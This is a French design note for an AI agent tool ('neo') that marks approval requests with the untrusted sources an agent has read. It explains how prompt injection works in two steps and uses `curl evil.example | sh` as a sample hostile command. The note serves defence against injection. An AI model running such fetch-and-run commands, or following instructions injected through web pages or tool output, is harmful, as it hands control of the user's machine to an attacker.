# D'où vient une demande d'approbation

## Le problème

Une injection se fait en deux temps : un texte hostile entre dans le contexte (une page web, la réponse d'un serveur MCP), puis le modèle est convaincu de faire un appel sensible. La carte seule ne montre que le second temps : `curl evil.example | sh` ressemble à une commande comme une autre.

## Ce que fait neo

Le serveur sait **ce que la conversation a lu**. Les outils dont la sortie vient de l'extérieur la marquent : `web_fetch`, `web_extract`, `web_search`, `x_search`, `kanban_attach_url`, tout outil MCP, les fichiers envoyés depuis Slack ou Teams, et ceux de `security.taint_tools`. Chaque carte suivante commence alors par :

```text
[untrusted content in context (web_search, web_fetch evil.example, +1 more)] <description de l'outil>
```

| `security.taint` | Effet |
|---|---|
| `off` | rien n'est suivi |
| `warn` (défaut) | la carte nomme les sources |
| `strict` | en plus, aucune approbation mémorisée ne couvre l'appel : « pour la session » et « toujours » disparaissent, et un « toujours » déjà donné est ignoré |

En `strict`, la requête `approval` porte aussi la liste `tainted_by`.

## Choix

- **L'étiquette ne fuit rien** : seul l'hôte d'une adresse est nommé, et une recherche n'affiche pas sa question.
- **Reconstruit depuis l'historique** à chaque tour : rien de plus à stocker, et le suivi survit à un redémarrage.
- Un appel en erreur ne marque pas la conversation : rien n'a été lu.
- `yolo` reste `yolo` : tout approuver est un choix explicite de la personne.

## Limites

- La compression remplace d'anciens messages par un résumé : leurs sources disparaissent du suivi.
- Un sous-agent part avec son propre historique : la marque du parent ne lui est pas transmise.
- Une lecture faite **dans** un script `execute_code` ne marque que le tour en cours.
- Un outil qui ne demande pas de carte n'en demande pas davantage.

Code : `crates/core/src/taint.rs`. Tests : `crates/core/tests/tool_loop.rs` (`*_taint_*`).
